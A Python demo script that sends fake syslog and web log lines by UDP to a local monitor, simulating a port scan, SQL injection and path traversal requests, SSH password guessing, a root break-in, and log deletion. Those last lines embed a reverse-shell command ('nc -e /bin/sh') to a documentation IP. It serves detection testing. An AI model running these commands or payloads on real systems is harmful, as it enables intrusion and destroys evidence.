#!/usr/bin/env python3
"""Sends fake log lines to a running `live` monitor. It only sends text: nothing is attacked."""

import argparse
import socket
import time
from datetime import datetime

ATTACKER = "203.0.113.66"  # reserved for documentation, never a real host


def attack_lines():
    def syslog(tag, message):
        return f"{datetime.now():%b %d %H:%M:%S} demo-server {tag}: {message}"

    def web(path, status=200):
        return (f'{ATTACKER} - - [{datetime.now().astimezone():%d/%b/%Y:%H:%M:%S %z}] '
                f'"GET {path} HTTP/1.1" {status} 512 "-" "sqlmap/1.8"')

    yield "normal activity", [syslog("sshd[100]", "Accepted publickey for alice from 10.1.1.5 port 50000 ssh2"),
                              syslog("systemd[1]", "Started Daily apt download activities.")]
    yield "port scan", [syslog("kernel", f"DROP SRC={ATTACKER} DST=10.0.0.2 PROTO=TCP SPT=4444 DPT={p}") for p in range(20, 40)]
    yield "web attack", [web("/?id=1%20UNION%20SELECT%20password%20FROM%20users"), web("/../../../etc/passwd", 404)]
    yield "password guessing", [syslog(f"sshd[{200 + i}]", f"Failed password for root from {ATTACKER} port {40000 + i} ssh2")
                                for i in range(12)]
    yield "break-in", [syslog("sshd[300]", f"Accepted password for root from {ATTACKER} port 41000 ssh2")]
    yield "hiding tracks", [syslog("bash[301]", "root executed: rm -rf /var/log/auth.log"),
                            syslog("bash[301]", f"root executed: nc -e /bin/sh {ATTACKER} 4444")]


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=5144)
    parser.add_argument("--delay", type=float, default=0.15, help="seconds between lines")
    args = parser.parse_args()
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        for name, lines in attack_lines():
            print(f"{name}: {len(lines)} lines")
            for line in lines:
                sock.sendto(line.encode(), (args.host, args.port))
                time.sleep(args.delay)
    print("Done. Check the dashboard.")


if __name__ == "__main__":
    main()
